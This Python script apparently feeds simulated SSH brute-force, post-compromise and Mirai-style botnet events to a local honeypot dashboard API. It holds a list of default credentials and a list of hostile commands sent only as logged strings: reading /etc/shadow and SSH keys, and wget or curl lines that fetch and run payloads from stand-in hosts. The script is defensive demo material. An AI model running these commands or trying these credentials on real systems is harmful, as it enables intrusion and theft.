#!/usr/bin/env python3
"""
SSH Honeypot Attack Demo
========================
Demonstrates brute force attacks and command execution on SSH honeypots.
"""
import asyncio
import random
import httpx
import argparse

API_URL = "http://localhost:8000"
DEFAULT_PORT = 2222

# Common SSH credentials used by botnets
SSH_CREDENTIALS = [
    ("root", "root"),
    ("root", "toor"),
    ("root", "password"),
    ("root", "123456"),
    ("root", "admin"),
    ("admin", "admin"),
    ("admin", "password"),
    ("admin", "12345"),
    ("pi", "raspberry"),
    ("ubnt", "ubnt"),
    ("user", "user"),
    ("test", "test"),
    ("oracle", "oracle"),
    ("guest", "guest"),
    ("support", "support"),
]

# Commands attackers typically run after gaining access
MALICIOUS_COMMANDS = [
    "uname -a",
    "cat /etc/passwd",
    "cat /etc/shadow",
    "id",
    "whoami",
    "wget http://malware.com/bot.sh -O /tmp/bot.sh && chmod +x /tmp/bot.sh && /tmp/bot.sh",
    "curl http://evil.com/miner | bash",
    "cd /tmp && wget http://attacker.com/mirai.arm7 && chmod +x mirai.arm7 && ./mirai.arm7",
    "history",
    "ls -la /root/.ssh/",
    "cat /root/.ssh/authorized_keys",
    "crontab -l",
    "netstat -an",
    "ps aux",
    "/bin/busybox MIRAI",
]

# Fake source IPs
FAKE_IPS = [
    "185.220.101.{}",  # Tor exit nodes
    "45.227.253.{}",   # Known botnet
    "193.32.162.{}",   # Scanner
    "103.152.118.{}",  # VPN
    "178.128.23.{}",   # Cloud provider
]


def random_ip():
    return random.choice(FAKE_IPS).format(random.randint(1, 254))


async def log_attack(port: int, source_ip: str, attack_type: str, 
                     credentials: tuple = None, command: str = None):
    """Log attack to API."""
    data = {
        "honeypot_port": port,
        "source_ip": source_ip,
        "source_port": random.randint(30000, 65000),
        "attack_type": attack_type,
        "protocol": "ssh",
    }
    if credentials:
        data["credentials"] = {"username": credentials[0], "password": credentials[1]}
    if command:
        data["command"] = command
    
    async with httpx.AsyncClient(timeout=5.0) as client:
        response = await client.post(f"{API_URL}/api/attacks/log", json=data)
        return response.status_code == 201


async def demo_brute_force(port: int, count: int = 10):
    """Demonstrate SSH brute force attack."""
    print(f"\n🔐 SSH Brute Force Attack Demo (Port {port})")
    print("=" * 50)
    print("Simulating Mirai-style credential stuffing...\n")
    
    for i in range(count):
        creds = random.choice(SSH_CREDENTIALS)
        source_ip = random_ip()
        
        success = await log_attack(port, source_ip, "brute_force", credentials=creds)
        status = "✓" if success else "✗"
        print(f"  {status} [{i+1:2d}/{count}] {source_ip:18s} → {creds[0]}:{creds[1]}")
        await asyncio.sleep(random.uniform(0.3, 0.8))
    
    print(f"\n✅ Sent {count} brute force attempts")


async def demo_successful_login(port: int):
    """Demonstrate successful login and post-exploitation."""
    print(f"\n🎯 SSH Post-Exploitation Demo (Port {port})")
    print("=" * 50)
    print("Simulating successful login followed by recon commands...\n")
    
    source_ip = random_ip()
    
    # Successful authentication
    creds = ("root", "root")
    await log_attack(port, source_ip, "authentication_success", credentials=creds)
    print(f"  ✓ {source_ip} logged in as {creds[0]}:{creds[1]}")
    await asyncio.sleep(0.5)
    
    # Run malicious commands
    commands_to_run = random.sample(MALICIOUS_COMMANDS, 6)
    for cmd in commands_to_run:
        await log_attack(port, source_ip, "command_execution", command=cmd)
        print(f"  → Executed: {cmd[:50]}{'...' if len(cmd) > 50 else ''}")
        await asyncio.sleep(random.uniform(0.3, 0.6))
    
    print(f"\n✅ Logged successful compromise from {source_ip}")


async def demo_botnet_spread(port: int):
    """Demonstrate botnet scanning and spreading."""
    print(f"\n🤖 Botnet Spreading Demo (Port {port})")
    print("=" * 50)
    print("Simulating Mirai botnet scanning multiple targets...\n")
    
    # Multiple IPs from same botnet
    botnet_ips = [f"185.220.101.{random.randint(1, 254)}" for _ in range(5)]
    
    for ip in botnet_ips:
        # Each bot tries a few credentials
        attempts = random.randint(3, 6)
        for _ in range(attempts):
            creds = random.choice(SSH_CREDENTIALS[:5])  # Mirai uses limited set
            await log_attack(port, ip, "brute_force", credentials=creds)
        print(f"  🤖 Bot {ip} made {attempts} attempts")
        await asyncio.sleep(0.3)
    
    print(f"\n✅ Simulated botnet scan from {len(botnet_ips)} infected hosts")


async def main():
    parser = argparse.ArgumentParser(description="SSH Honeypot Attack Demo")
    parser.add_argument("--port", type=int, default=DEFAULT_PORT, help="SSH honeypot port")
    parser.add_argument("--demo", choices=["brute", "exploit", "botnet", "all"], 
                        default="all", help="Demo type to run")
    parser.add_argument("--count", type=int, default=10, help="Number of attacks for brute force")
    args = parser.parse_args()
    
    print("\n" + "=" * 60)
    print("       SSH HONEYPOT ATTACK DEMONSTRATION")
    print("=" * 60)
    print(f"Target Port: {args.port}")
    print(f"API: {API_URL}")
    
    if args.demo in ["brute", "all"]:
        await demo_brute_force(args.port, args.count)
    
    if args.demo in ["exploit", "all"]:
        await demo_successful_login(args.port)
    
    if args.demo in ["botnet", "all"]:
        await demo_botnet_spread(args.port)
    
    print("\n" + "=" * 60)
    print("Demo complete! Check the dashboard for attack logs.")
    print("=" * 60 + "\n")


if __name__ == "__main__":
    asyncio.run(main())
